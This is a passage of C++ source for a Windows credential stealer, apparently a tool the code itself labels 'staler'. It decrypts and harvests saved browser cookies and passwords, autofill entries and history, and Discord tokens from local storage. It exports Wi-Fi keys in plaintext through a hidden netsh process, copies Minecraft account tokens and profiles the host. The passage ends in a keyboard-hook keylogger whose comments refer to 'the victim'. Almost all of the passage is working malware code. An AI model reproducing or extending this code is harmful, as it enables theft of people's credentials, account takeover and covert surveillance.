            cb(k.substr(0, k.size() - 8), v);
        });
    });
}

void walk_log(const std::vector<uint8_t>& raw,
              const std::function<void(const std::string&, const std::string&)>& cb) {
    const size_t kBlock = 32768, kHdr = 7;
    std::vector<uint8_t> pending;
    size_t off = 0;

    auto process = [&](const uint8_t* d, size_t n) {
        if (n < 12) return;
        const uint32_t count = rd32le(d + 8);
        if (count > 1000000) return;
        size_t p = 12;
        for (uint32_t i = 0; i < count; ++i) {
            if (p >= n) break;
            const uint8_t tag = d[p++];
            uint64_t kl = 0;
            if (!read_varint(d, n, p, kl) || kl > n - p) break;
            std::string key((const char*)d + p, (size_t)kl);
            p += (size_t)kl;
            if (tag == 1) {
                uint64_t vl = 0;
                if (!read_varint(d, n, p, vl) || vl > n - p) break;
                cb(key, std::string((const char*)d + p, (size_t)vl));
                p += (size_t)vl;
            } else if (tag != 0) {
                break;
            }
        }
    };

    while (off + kHdr <= raw.size()) {
        const size_t boff = off % kBlock;
        if (kBlock - boff < kHdr) {
            off += kBlock - boff;
            continue;
        }
        const uint16_t len = rd16le(raw.data() + off + 4);
        const uint8_t type = raw[off + 6];
        if (type == 0 && len == 0) {
            off += kBlock - boff;
            continue;
        }
        if (len > kBlock - boff - kHdr || off + kHdr + len > raw.size()) break;
        const uint8_t* d = raw.data() + off + kHdr;
        if (type == 1) {
            pending.assign(d, d + len);
            process(pending.data(), pending.size());
            pending.clear();
        } else if (type == 2) {
            pending.assign(d, d + len);
        } else if (type == 3) {
            pending.insert(pending.end(), d, d + len);
        } else if (type == 4) {
            pending.insert(pending.end(), d, d + len);
            process(pending.data(), pending.size());
            pending.clear();
        } else {
            break;
        }
        if (pending.size() > (16u << 20)) pending.clear();
        off += kHdr + len;
    }
}

std::string json_unescape_quoted(const std::string& s) {
    if (s.size() < 2 || s.front() != '"' || s.back() != '"') return s;
    std::string o;
    o.reserve(s.size());
    for (size_t i = 1; i + 1 < s.size(); ++i) {
        char c = s[i];
        if (c != '\\') {
            o += c;
            continue;
        }
        if (++i + 1 > s.size()) break;
        const char e = s[i];
        switch (e) {
            case 'n': o += '\n'; break;
            case 'r': o += '\r'; break;
            case 't': o += '\t'; break;
            case 'b': o += '\b'; break;
            case 'f': o += '\f'; break;
            case '"': o += '"'; break;
            case '\\': o += '\\'; break;
            case '/': o += '/'; break;
            case 'u':
                if (i + 4 < s.size()) i += 4;
                break;
            default: o += e; break;
        }
    }
    return o;
}

std::string dom_value_string(const std::vector<uint8_t>& v) {
    if (v.empty()) return {};
    if (v[0] == 0) {
        std::wstring w;
        for (size_t i = 1; i + 1 < v.size(); i += 2)
            w.push_back((wchar_t)((uint16_t)v[i] | ((uint16_t)v[i + 1] << 8)));
        return utf8(w);
    }
    if (v[0] == 1) {
        std::string s(v.begin() + 1, v.end());
        return json_unescape_quoted(s);
    }
    return json_unescape_quoted(std::string(v.begin(), v.end()));
}

bool token_char(unsigned char c) {
    return std::isalnum(c) || c == '_' || c == '-';
}

void extract_tokens(const std::string& s, std::vector<std::string>& found) {
    const size_t n = s.size();
    for (size_t i = 0; i < n;) {
        if (s[i] == 'm' && i + 4 <= n && s.compare(i, 4, "mfa.") == 0) {
            size_t j = i + 4;
            while (j < n && token_char((unsigned char)s[j])) ++j;
            const size_t len = j - (i + 4);
            if (len >= 70 && len <= 120) {
                found.push_back(s.substr(i, j - i));
                i = j;
                continue;
            }
        }
        if (!token_char((unsigned char)s[i]) && s[i] != '.') {
            ++i;
            continue;
        }
        size_t j = i;
        while (j < n && (token_char((unsigned char)s[j]) || s[j] == '.')) ++j;
        if (j - i <= 160) {
            const std::string run = s.substr(i, j - i);
            const size_t d1 = run.find('.');
            if (d1 != std::string::npos) {
                const size_t d2 = run.find('.', d1 + 1);
                if (d2 != std::string::npos && run.find('.', d2 + 1) == std::string::npos) {
                    const std::string a = run.substr(0, d1);
                    const std::string b = run.substr(d1 + 1, d2 - d1 - 1);
                    const std::string c = run.substr(d2 + 1);
                    bool ok = a.size() >= 20 && a.size() <= 28 && b.size() >= 5 && b.size() <= 10 &&
                              c.size() >= 27 && c.size() <= 80;
                    if (ok) {
                        std::string ta = a;
                        for (char& ch : ta) {
                            if (ch == '-') ch = '+';
                            else if (ch == '_') ch = '/';
                        }
                        const auto id = b64_decode(ta);
                        ok = id.size() >= 15 && id.size() <= 22;
                        for (uint8_t x : id) if (x < '0' || x > '9') { ok = false; break; }
                    }
                    if (ok) found.push_back(run);
                }
            }
        }
        i = (j > i) ? j : i + 1;
    }
}

void emit_tokens(const std::string& text, const std::string& browser,
                 const std::string& profile, const std::string& source) {
    std::vector<std::string> found;
    extract_tokens(text, found);
    for (const std::string& tok : found) {
        if (!g_tokens_seen.insert(tok).second) continue;
        g_tokens += one_line(browser) + "\t" + one_line(profile) + "\t" + one_line(source) + "\t" +
                    one_line(tok) + "\n";
    }
}

void scan_decrypted_blob(const std::vector<uint8_t>& blob, const OscryptKey& key,
                         const std::string& browser, const std::string& profile,
                         const std::string& source) {
    if (blob.empty() || blob.size() > (2u << 20)) return;
    auto plain = oscrypt_decrypt(blob, key);
    if (!plain) return;
    emit_tokens(std::string(plain->begin(), plain->end()), browser, profile, source);
}

void scan_token_value(const std::vector<uint8_t>& val, const OscryptKey& key,
                      const std::string& browser, const std::string& profile,
                      const std::string& source) {
    const std::string text = dom_value_string(val);
    emit_tokens(text, browser, profile, source);

    static const char kPrefix[] = "dQw4w9WgXcQ:";
    if (text.rfind(kPrefix, 0) == 0) {
        std::string b64 = text.substr(sizeof(kPrefix) - 1);
        for (char& c : b64) {
            if (c == '-') c = '+';
            else if (c == '_') c = '/';
        }
        auto blob = b64_decode(b64);
        if (!blob.empty()) scan_decrypted_blob(blob, key, browser, profile, source);
    }
    if (text.rfind("v10", 0) == 0 || text.rfind("v11", 0) == 0) {
        scan_decrypted_blob(std::vector<uint8_t>(text.begin(), text.end()), key, browser, profile,
                            source);
    }
    if (val.size() >= 16 && val[0] == 1 && val[1] == 0 && val[2] == 0 && val[3] == 0) {
        scan_decrypted_blob(val, key, browser, profile, source);
    }
}

void consider_leveldb_record(const std::string& raw_key, const std::string& raw_val,
                             const OscryptKey& key, const std::string& browser,
                             const std::string& profile, const std::string& source) {
    if (raw_val.empty() || raw_val.size() > (1u << 20)) return;
    std::string kl = raw_key;
    for (char& c : kl) c = (char)std::tolower((unsigned char)c);
    bool hit = kl.find("token") != std::string::npos || kl.find("discord") != std::string::npos;
    if (!hit) hit = raw_val.find("dQw4w9WgXcQ") != std::string::npos;
    if (!hit) return;
    std::vector<uint8_t> val(raw_val.begin(), raw_val.end());
    scan_token_value(val, key, browser, profile, source);
}

void scan_leveldb_dir(const fs::path& dir, const OscryptKey& key, const std::string& browser,
                      const std::string& profile) {
    std::error_code ec;
    if (!fs::exists(dir, ec) || !fs::is_directory(dir, ec)) return;
    int files = 0;
    size_t total = 0;
    for (fs::directory_iterator it(dir, ec), end; it != end && files < 96; it.increment(ec)) {
        if (ec) break;
        std::error_code dec;
        if (!it->is_regular_file(dec)) continue;
        const std::wstring ext = it->path().extension().wstring();
        if (ext != L".log" && ext != L".ldb" && ext != L".sst") continue;
        auto raw = read_file(it->path().wstring());
        if (!raw || raw->empty() || raw->size() > (32u << 20)) continue;
        total += raw->size();
        if (total > (128u << 20)) break;
        ++files;
        const std::string source = utf8(it->path().filename().wstring());
        auto cb = [&](const std::string& k, const std::string& v) {
            consider_leveldb_record(k, v, key, browser, profile, source);
        };
        if (ext == L".log") walk_log(*raw, cb);
        else walk_sstable(*raw, cb);
        if (raw->size() <= (4u << 20))
            emit_tokens(std::string(raw->begin(), raw->end()), browser, profile,
                        source + " (raw)");
    }
}

// ---------------------------------------------------------------- sqlite

std::string col_text(sqlite3_stmt* st, int i) {
    const unsigned char* t = sqlite3_column_text(st, i);
    int n = sqlite3_column_bytes(st, i);
    return (t && n > 0) ? std::string((const char*)t, (size_t)n) : std::string();
}

sqlite3* open_copy(const fs::path& src, const fs::path& dst) {
    std::error_code ec;
    fs::remove(dst, ec);
    {
        fs::path w = dst;
        w += L"-wal";
        fs::remove(w, ec);
    }
    if (!copy_shared_file(src.wstring(), dst.wstring())) return nullptr;
    {
        fs::path sw = src;
        sw += L"-wal";
        fs::path dw = dst;
        dw += L"-wal";
        copy_shared_file(sw.wstring(), dw.wstring()); // absent WAL is normal
    }
    sqlite3* db = nullptr;
    if (sqlite3_open_v2(utf8(dst.wstring()).c_str(), &db, SQLITE_OPEN_READWRITE, nullptr) != SQLITE_OK) {
        if (db) sqlite3_close(db);
        return nullptr;
    }
    return db;
}

void collect_cookies(sqlite3* db, const OscryptKey& key, const std::string& browser,
                     const std::string& profile) {
    int dbver = 0;
    {
        sqlite3_stmt* st = nullptr;
        if (sqlite3_prepare_v2(db, "SELECT value FROM meta WHERE key='version'", -1, &st, nullptr) == SQLITE_OK) {
            if (sqlite3_step(st) == SQLITE_ROW) {
                std::string v = col_text(st, 0);
                if (!v.empty()) dbver = std::atoi(v.c_str());
            }
            sqlite3_finalize(st);
        }
    }

    sqlite3_stmt* st = nullptr;
    if (sqlite3_prepare_v2(db,
            "SELECT host_key,name,value,encrypted_value,path FROM cookies",
            -1, &st, nullptr) != SQLITE_OK) return;

    while (sqlite3_step(st) == SQLITE_ROW) {
        std::string host = col_text(st, 0);
        std::string name = col_text(st, 1);
        std::string plain = col_text(st, 2);
        std::string path = col_text(st, 4);

        if (plain.empty()) {
            const void* blob = sqlite3_column_blob(st, 3);
            int n = sqlite3_column_bytes(st, 3);
            if (!blob || n <= 0) continue;
            std::vector<uint8_t> b((const uint8_t*)blob, (const uint8_t*)blob + n);
            const bool is_v20 = b.size() >= 3 && std::memcmp(b.data(), "v20", 3) == 0;
            auto dec = oscrypt_decrypt(b, key);
            if (!dec) continue;
            if ((dbver >= 24 || is_v20) && dec->size() >= 32)
                dec->erase(dec->begin(), dec->begin() + 32);
            plain.assign(dec->begin(), dec->end());
        }
        if (name.empty()) continue;
        add_cookie(browser, profile, host, name, plain, path);
    }
    sqlite3_finalize(st);
}

void collect_logins(sqlite3* db, const OscryptKey& key, const std::string& browser,
                    const std::string& profile) {
    sqlite3_stmt* st = nullptr;
    if (sqlite3_prepare_v2(db,
            "SELECT origin_url,username_value,password_value FROM logins",
            -1, &st, nullptr) != SQLITE_OK) return;

    while (sqlite3_step(st) == SQLITE_ROW) {
        std::string origin = col_text(st, 0);
        std::string user = col_text(st, 1);
        const void* blob = sqlite3_column_blob(st, 2);
        int n = sqlite3_column_bytes(st, 2);
        if (!blob || n <= 0) continue;
        std::vector<uint8_t> b((const uint8_t*)blob, (const uint8_t*)blob + n);
        auto dec = oscrypt_decrypt(b, key);
        if (!dec) continue;
        std::string pass(dec->begin(), dec->end());
        if (user.empty() && pass.empty()) continue;
        add_login(browser, profile, origin, user, pass);
    }
    sqlite3_finalize(st);
}

// Copies over 512 MB are refused — a browser that heavy is not worth the temp hit.
constexpr uintmax_t kMaxDbCopy = 512ULL << 20;

bool file_under(const fs::path& p, uintmax_t cap) {
    std::error_code ec;
    const uintmax_t sz = fs::file_size(p, ec);
    return !ec && sz <= cap;
}

// Chrome timestamps: microseconds since 1601-01-01 UTC.
std::string chrome_time(int64_t us) {
    if (us <= 0) return "-";
    ULARGE_INTEGER u;
    u.QuadPart = (uint64_t)us * 10ULL;
    FILETIME ft{u.LowPart, u.HighPart};
    SYSTEMTIME st{};
    if (!FileTimeToSystemTime(&ft, &st)) return "-";
    char b[32]{};
    snprintf(b, sizeof(b), "%04u-%02u-%02u %02u:%02u:%02u", st.wYear, st.wMonth, st.wDay,
             st.wHour, st.wMinute, st.wSecond);
    return b;
}

void collect_autofill(sqlite3* db, const std::string& browser, const std::string& profile) {
    sqlite3_stmt* st = nullptr;
    if (sqlite3_prepare_v2(db,
            "SELECT name,value,date_last_used FROM autofill "
            "ORDER BY date_last_used DESC LIMIT 5000",
            -1, &st, nullptr) != SQLITE_OK)
        return;
    const std::string entry =
        "Autofills/" + file_part(browser) + "." + file_part(profile) + ".txt";
    std::string& file = g_autofill_files[entry];
    if (file.empty()) file = "# browser\tprofile\tname\tvalue\tlast_used\n";
    while (sqlite3_step(st) == SQLITE_ROW) {
        const std::string name = col_text(st, 0);
        if (name.empty()) continue;
        file += one_line(browser) + "\t" + one_line(profile) + "\t" + one_line(name) + "\t" +
                one_line(col_text(st, 1)) + "\t" + chrome_time(sqlite3_column_int64(st, 2)) + "\n";
    }
    sqlite3_finalize(st);
}

void collect_history(sqlite3* db, const std::string& browser, const std::string& profile) {
    sqlite3_stmt* st = nullptr;
    if (sqlite3_prepare_v2(db,
            "SELECT url,title,visit_count,last_visit_time FROM urls "
            "ORDER BY last_visit_time DESC LIMIT 1000",
            -1, &st, nullptr) != SQLITE_OK)
        return;
    const std::string entry =
        "Browser/" + file_part(browser) + "." + file_part(profile) + ".txt";
    std::string& file = g_browser_files[entry];
    if (file.empty()) file = "# browser\tprofile\turl\ttitle\tvisits\tlast_visit\n";
    while (sqlite3_step(st) == SQLITE_ROW) {
        const std::string url = col_text(st, 0);
        if (url.empty()) continue;
        file += one_line(browser) + "\t" + one_line(profile) + "\t" + one_line(url) + "\t" +
                one_line(col_text(st, 1)) + "\t" + std::to_string(sqlite3_column_int64(st, 2)) +
                "\t" + chrome_time(sqlite3_column_int64(st, 3)) + "\n";
    }
    sqlite3_finalize(st);
}

void dump_profile(const wchar_t* browser_w, const std::wstring& profile_w, const fs::path& pdir,
                  const OscryptKey& key, const fs::path& tmp, uint16_t flags) {
    const std::string browser = utf8(browser_w);
    const std::string profile = utf8(profile_w);
    std::error_code ec;

    if (flags & 1u) {
        const fs::path cookie_candidates[] = {pdir / L"Network" / L"Cookies", pdir / L"Cookies"};
        for (const fs::path& src : cookie_candidates) {
            if (!fs::exists(src, ec)) continue;
            if (sqlite3* db = open_copy(src, tmp / L"cookies.db")) {
                collect_cookies(db, key, browser, profile);
                sqlite3_close(db);
            }
            break;
        }
    }
    if (flags & 2u) {
        const wchar_t* login_files[] = {L"Login Data", L"Login Data For Account"};
        for (const wchar_t* lf : login_files) {
            if (!fs::exists(pdir / lf, ec)) continue;
            if (sqlite3* db = open_copy(pdir / lf, tmp / L"logins.db")) {
                collect_logins(db, key, browser, profile);
                sqlite3_close(db);
            }
        }
    }
    // Autofill and history have no collect toggle; they ride the browser target bits.
    if (const fs::path af = pdir / L"Web Data"; fs::exists(af, ec) && file_under(af, kMaxDbCopy)) {
        if (sqlite3* db = open_copy(af, tmp / L"autofill.db")) {
            collect_autofill(db, browser, profile);
            sqlite3_close(db);
        }
    }
    if (const fs::path hi = pdir / L"History"; fs::exists(hi, ec) && file_under(hi, kMaxDbCopy)) {
        if (sqlite3* db = open_copy(hi, tmp / L"history.db")) {
            collect_history(db, browser, profile);
            sqlite3_close(db);
        }
    }
    if (flags & 8u)
        scan_leveldb_dir(pdir / L"Local Storage" / L"leveldb", key, browser, profile);
}

// Firefox keeps moz_cookies.value in plaintext. Profile folders are named
// "<8-char salt>.<profile name>"; strip the salt for the output filename.
std::string firefox_profile_label(const std::wstring& dirname) {
    std::string n = utf8(dirname);
    if (n.size() > 9 && n[8] == '.') {
        bool salt = true;
        for (size_t i = 0; i < 8; ++i) {
            if (!std::isalnum((unsigned char)n[i])) { salt = false; break; }
        }
        if (salt) return n.substr(9);
    }
    return n;
}

void collect_firefox(const fs::path& root, const fs::path& tmp) {
    std::error_code ec;
    const fs::path profiles_dir = root / L"Profiles";
    if (!fs::exists(profiles_dir, ec)) return;
    int idx = 0;
    for (fs::directory_iterator it(profiles_dir, ec), end; it != end; it.increment(ec)) {
        if (ec) break;
        std::error_code dec;
        if (!it->is_directory(dec)) continue;
        const fs::path src = it->path() / L"cookies.sqlite";
        if (!fs::exists(src, dec)) continue;
        const fs::path dst = tmp / (L"ff_cookies_" + std::to_wstring(++idx) + L".db");
        sqlite3* db = open_copy(src, dst);
        if (!db) continue;
        sqlite3_stmt* st = nullptr;
        if (sqlite3_prepare_v2(db, "SELECT host,name,value,path FROM moz_cookies",
                               -1, &st, nullptr) == SQLITE_OK) {
            const std::string profile = firefox_profile_label(it->path().filename().wstring());
            while (sqlite3_step(st) == SQLITE_ROW) {
                std::string host = col_text(st, 0);
                std::string name = col_text(st, 1);
                std::string value = col_text(st, 2);
                std::string path = col_text(st, 3);
                if (name.empty()) continue;
                add_cookie("firefox", profile, host, name, value, path);
            }
            sqlite3_finalize(st);
        }
        sqlite3_close(db);
    }
}

// ---------------------------------------------------------------- extra sources

bool run_hidden(const std::wstring& cmd, DWORD timeout_ms) {
    STARTUPINFOW si{};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi{};
    std::wstring mutable_cmd = cmd; // CreateProcess writes to the buffer
    if (!CreateProcessW(nullptr, mutable_cmd.data(), nullptr, nullptr, FALSE,
                        CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi))
        return false;
    const DWORD wr = WaitForSingleObject(pi.hProcess, timeout_ms);
    if (wr != WAIT_OBJECT_0) TerminateProcess(pi.hProcess, 1);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return wr == WAIT_OBJECT_0;
}

std::string xml_first(const std::string& s, const char* tag) {
    const std::string open = std::string("<") + tag + ">";
    size_t a = s.find(open);
    if (a == std::string::npos) return {};
    a += open.size();
    const std::string close = std::string("</") + tag + ">";
    const size_t b = s.find(close, a);
    if (b == std::string::npos) return {};
    std::string v = s.substr(a, b - a);
    auto rep = [&](const char* from, const char* to) {
        size_t p = 0;
        while ((p = v.find(from, p)) != std::string::npos) {
            v.replace(p, std::strlen(from), to);
            p += std::strlen(to);
        }
    };
    rep("&amp;", "&");
    rep("&lt;", "<");
    rep("&gt;", ">");
    rep("&quot;", "\"");
    rep("&apos;", "'");
    return v;
}

// netsh writes one XML per profile; the first <name> is the profile name (the
// SSID copy inside <SSID> comes later in the document).
std::string collect_wifi(const fs::path& tmp) {
    std::string out = "# ssid\tpassword\n";
    const fs::path dir = tmp / L"wifi";
    std::error_code ec;
    fs::create_directories(dir, ec);
    const std::wstring cmd =
        L"netsh wlan export profile key=clear folder=\"" + dir.wstring() + L"\"";
    run_hidden(cmd, 15000);

    int files = 0;
    for (fs::directory_iterator it(dir, ec), end; it != end && files < 64; it.increment(ec)) {
        if (ec) break;
        std::error_code dec;
        if (!it->is_regular_file(dec)) continue;
        if (it->path().extension() != L".xml") continue;
        ++files;
        auto raw = read_file(it->path().wstring());
        if (!raw || raw->empty() || raw->size() > (1u << 20)) continue;
        const std::string xml(raw->begin(), raw->end());
        const std::string ssid = xml_first(xml, "name");
        if (ssid.empty()) continue;
        out += one_line(ssid) + "\t" + one_line(xml_first(xml, "keyMaterial")) + "\n";
    }
    return out;
}

std::string http_get(const wchar_t* url) {
    URL_COMPONENTS uc{};
    uc.dwStructSize = sizeof(uc);
    wchar_t host[256]{}, path[1024]{}, extra[1024]{};
    uc.lpszHostName = host;
    uc.dwHostNameLength = 256;
    uc.lpszUrlPath = path;
    uc.dwUrlPathLength = 1024;
    uc.lpszExtraInfo = extra;
    uc.dwExtraInfoLength = 1024;
    if (!WinHttpCrackUrl(url, 0, 0, &uc)) return {};
    std::wstring target = path;
    target += extra;

    HINTERNET h = WinHttpOpen(L"staler/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                              WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!h) return {};
    WinHttpSetTimeouts(h, 5000, 5000, 5000, 5000);

    std::string body;
    HINTERNET c = WinHttpConnect(h, host, uc.nPort, 0);
    if (c) {
        const DWORD flags = (uc.nScheme == INTERNET_SCHEME_HTTPS) ? WINHTTP_FLAG_SECURE : 0;
        HINTERNET r = WinHttpOpenRequest(c, L"GET", target.c_str(), nullptr,
                                         WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
        if (r) {
            if (WinHttpSendRequest(r, nullptr, 0, nullptr, 0, 0, 0) &&
                WinHttpReceiveResponse(r, nullptr)) {
                DWORD status = 0, len = sizeof(status);
                if (WinHttpQueryHeaders(r, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                                        nullptr, &status, &len, nullptr) &&
                    status >= 200 && status < 300) {
                    for (;;) {
                        DWORD avail = 0;
                        if (!WinHttpQueryDataAvailable(r, &avail) || avail == 0) break;
                        if (body.size() + avail > (64u << 10)) break;
                        std::vector<char> buf(avail);
                        DWORD got = 0;
                        if (!WinHttpReadData(r, buf.data(), avail, &got) || got == 0) break;
                        body.append(buf.data(), got);
                    }
                }
            }
            WinHttpCloseHandle(r);
        }
        WinHttpCloseHandle(c);
    }
    WinHttpCloseHandle(h);
    return body;
}

void add_raw_file(const std::string& entry, const fs::path& p) {
    std::error_code ec;
    if (!fs::exists(p, ec)) return;
    auto raw = read_file(p.wstring());
    if (!raw || raw->empty() || raw->size() > (4u << 20)) return;
    g_extra_files[entry] = std::string(raw->begin(), raw->end());
}

// The modern launcher keeps account tokens in plaintext JSON under .minecraft.
void collect_minecraft() {
    const std::wstring roaming = env_var(L"APPDATA");
    if (roaming.empty()) return;
    const fs::path mc = fs::path(roaming) / L".minecraft";
    add_raw_file("Minecraft/accounts.txt", mc / L"launcher_accounts.json");
    add_raw_file("Minecraft/usercache.txt", mc / L"usercache.json");
}

// ---------------------------------------------------------------- pcinfo

std::string build_pcinfo() {
    wchar_t comp[256]{}, user[256]{};
    DWORD cn = 256, un = 256;
    if (!GetComputerNameW(comp, &cn)) comp[0] = 0;
    if (!GetUserNameW(user, &un)) user[0] = 0;

    const std::wstring prod = reg_str(HKEY_LOCAL_MACHINE,
        L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", L"ProductName");
    const std::wstring disp = reg_str(HKEY_LOCAL_MACHINE,
        L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", L"DisplayVersion");
    const std::wstring build_s = reg_str(HKEY_LOCAL_MACHINE,
        L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", L"CurrentBuildNumber");
    const DWORD ubr = reg_dword(HKEY_LOCAL_MACHINE,
        L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", L"UBR", 0);
    const std::wstring cpu = reg_str(HKEY_LOCAL_MACHINE,
        L"HARDWARE\\DESCRIPTION\\System\\CentralProcessor\\0", L"ProcessorNameString");
    const std::wstring gpu = reg_str(HKEY_LOCAL_MACHINE,
        L"SYSTEM\\CurrentControlSet\\Control\\Class\\{4d36e968-e325-11ce-bfc1-08002be10318}\\0000",
        L"DriverDesc");

    SYSTEM_INFO si{};
    GetNativeSystemInfo(&si);
    const wchar_t* arch = L"x64";
    if (si.wProcessorArchitecture == PROCESSOR_ARCHITECTURE_ARM64) arch = L"arm64";
    else if (si.wProcessorArchitecture == PROCESSOR_ARCHITECTURE_INTEL) arch = L"x86";

    MEMORYSTATUSEX ms{};
    ms.dwLength = sizeof(ms);
    GlobalMemoryStatusEx(&ms);
    const double ram_gb = (double)ms.ullTotalPhys / (1024.0 * 1024.0 * 1024.0);

    SYSTEMTIME lt{};
    GetLocalTime(&lt);

    wchar_t line[1024]{};
    std::string s;
    auto add = [&](const wchar_t* k, const std::wstring& v) {
        s += utf8(k) + ": " + utf8(v) + "\n";
    };
    add(L"hostname", comp);
    add(L"username", user);
    add(L"os", prod.empty() ? L"Windows" : prod);
    swprintf(line, 1024, L"%ls.%lu", build_s.empty() ? L"0" : build_s.c_str(), (unsigned long)ubr);
    add(L"build", line);
    if (!disp.empty()) add(L"version", disp);
    add(L"arch", arch);
    add(L"cpu", cpu);
    swprintf(line, 1024, L"%u", (unsigned)si.dwNumberOfProcessors);
    add(L"cores", line);
    swprintf(line, 1024, L"%.1f GB", ram_gb);
    add(L"ram", line);
    if (!gpu.empty()) add(L"gpu", gpu);
    swprintf(line, 1024, L"%d x %d", (int)GetSystemMetrics(SM_CXVIRTUALSCREEN),
             (int)GetSystemMetrics(SM_CYVIRTUALSCREEN));
    add(L"screen", line);
    swprintf(line, 1024, L"%04u-%02u-%02u %02u:%02u:%02u", lt.wYear, lt.wMonth, lt.wDay,
             lt.wHour, lt.wMinute, lt.wSecond);
    add(L"local_time", line);
    return s;
}

// ---------------------------------------------------------------- keylogger
// WH_KEYBOARD_LL on a worker thread with its own message pump. Every stroke
// is tagged with the foreground window it landed in, so the log reads as
// per-window sessions instead of one undifferentiated stream. Chords log as
// [CTRL+C] — copy/paste is invisible otherwise. The buffer is written only
// by the hook thread and read only after stop() joins it, so the join is the
// happens-before edge and no lock is needed.

namespace keylog {

constexpr DWORD kWindowMs = 15000;   // capture window the payload waits out
constexpr size_t kCap = 512 * 1024;  // bounded: append stops past this

std::string g_buf;
bool g_at_line_start = true;
bool g_full = false;
bool g_caps = false;   // toggle bits we maintain ourselves: GetKeyboardState
bool g_num = false;    // on the hook thread does not see the victim's toggles
HWND g_last_wnd = nullptr;
HANDLE g_thread = nullptr;
DWORD g_tid = 0;
HHOOK g_hook = nullptr;
HKL g_hkl = nullptr;
unsigned g_keys = 0;
unsigned g_wins = 0;

void stamp(char* out, size_t n) {
    SYSTEMTIME st;
    GetLocalTime(&st);
    snprintf(out, n, "[%02u:%02u:%02u] ", st.wHour, st.wMinute, st.wSecond);
}

std::string process_of(DWORD pid) {
    std::string name;
    HANDLE p = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    if (p) {
        wchar_t path[MAX_PATH]{};
        DWORD n = MAX_PATH;
        if (QueryFullProcessImageNameW(p, 0, path, &n)) {
            const wchar_t* base = wcsrchr(path, L'\\');
            name = utf8(base ? base + 1 : path);
        }
        CloseHandle(p);
    }
    return name;
}

// hook thread only, and only when the foreground window actually moved —
// GetWindowText on another process reads the cached caption, no message
// round-trip, so a hung target cannot stall the hook
void note_window() {
    HWND w = GetForegroundWindow();
    if (w == g_last_wnd) return;
    g_last_wnd = w;
    ++g_wins;
    if (w) {
        DWORD tid = GetWindowThreadProcessId(w, nullptr);
        g_hkl = GetKeyboardLayout(tid);
    }
    wchar_t title[256]{};
    if (w) GetWindowTextW(w, title, 255);
    DWORD pid = 0;
    if (w) GetWindowThreadProcessId(w, &pid);
    const std::string proc = pid ? process_of(pid) : std::string{};
    char ts[24];
    stamp(ts, sizeof ts);
    if (!g_at_line_start) g_buf += "\n";
    g_buf += ts;
    g_buf += "=== ";
    if (!proc.empty()) {
        g_buf += proc;
        g_buf += " - ";
    }
    g_buf += utf8(std::wstring(title));
    g_buf += " ===\n";
    g_at_line_start = true;
}

bool is_modifier(DWORD vk) {
    switch (vk) {
        case VK_SHIFT: case VK_LSHIFT: case VK_RSHIFT:
        case VK_CONTROL: case VK_LCONTROL: case VK_RCONTROL:
        case VK_MENU: case VK_LMENU: case VK_RMENU:
        case VK_LWIN: case VK_RWIN:
        case VK_CAPITAL: case VK_NUMLOCK: case VK_SCROLL:
        case VK_PAUSE:
            return true;
        default: return false;
    }
}

// chord spelling: ToUnicode would give the character, but CTRL+SHIFT+T reads
// better than CTRL+SHIFT+t and survives layouts that put letters elsewhere
std::string key_name(DWORD vk) {
    if (vk >= 'A' && vk <= 'Z') return std::string(1, (char)vk);
    if (vk >= '0' && vk <= '9') return std::string(1, (char)vk);
    if (vk >= VK_F1 && vk <= VK_F24) return "F" + std::to_string(vk - VK_F1 + 1);
    switch (vk) {
        case VK_RETURN:   return "ENTER";
        case VK_TAB:      return "TAB";
        case VK_BACK:     return "BKSP";
        case VK_DELETE:   return "DEL";
        case VK_ESCAPE:   return "ESC";
        case VK_SPACE:    return "SPACE";
        case VK_HOME:     return "HOME";
        case VK_END:      return "END";
        case VK_PRIOR:    return "PGUP";
        case VK_NEXT:     return "PGDN";
        case VK_INSERT:   return "INS";
        case VK_LEFT:     return "LEFT";
        case VK_RIGHT:    return "RIGHT";
        case VK_UP:       return "UP";
        case VK_DOWN:     return "DOWN";
        case VK_SNAPSHOT: return "PRTSC";
        default: break;
    }
    if (vk >= VK_NUMPAD0 && vk <= VK_NUMPAD9)
        return "NUM" + std::to_string(vk - VK_NUMPAD0);
    switch (vk) {
        case VK_OEM_1:      return ";";
        case VK_OEM_PLUS:   return "=";
        case VK_OEM_MINUS:  return "-";
        case VK_OEM_COMMA:  return ",";
        case VK_OEM_PERIOD: return ".";
        case VK_OEM_2:      return "/";
        case VK_OEM_3:      return "`";
        case VK_OEM_4:      return "[";
        case VK_OEM_5:      return "\\";
        case VK_OEM_6:      return "]";
        case VK_OEM_7:      return "'";
        default: break;
    }
    return "VK" + std::to_string(vk);
}

void append(const std::string& s) {
    if (s.empty() || g_full) return;
    if (g_at_line_start) {
        char ts[24];
        stamp(ts, sizeof ts);
        g_buf += ts;
        g_at_line_start = false;
    }
    g_buf += s;
    ++g_keys;
    if (g_buf.size() >= kCap) {
        g_buf += "\n[log full - capture stopped]\n";
        g_full = true;
    }
}

void on_key(DWORD vk, DWORD scan) {
    // toggles flip our cached state first, then drop with the other modifiers
    if (vk == VK_CAPITAL || vk == VK_NUMLOCK || vk == VK_SCROLL) {
        if (vk == VK_CAPITAL) g_caps = !g_caps;
        if (vk == VK_NUMLOCK) g_num = !g_num;
        return;
    }
    if (is_modifier(vk)) return;
    note_window();

    const bool ctrl = (GetAsyncKeyState(VK_CONTROL) & 0x8000) != 0;
    const bool alt = (GetAsyncKeyState(VK_MENU) & 0x8000) != 0;
    const bool win = (GetAsyncKeyState(VK_LWIN) | GetAsyncKeyState(VK_RWIN)) & 0x8000;

    if (ctrl || alt || win) {
        std::string chord;
        if (ctrl) chord += "CTRL+";
        if (alt)  chord += "ALT+";
        if (win)  chord += "WIN+";
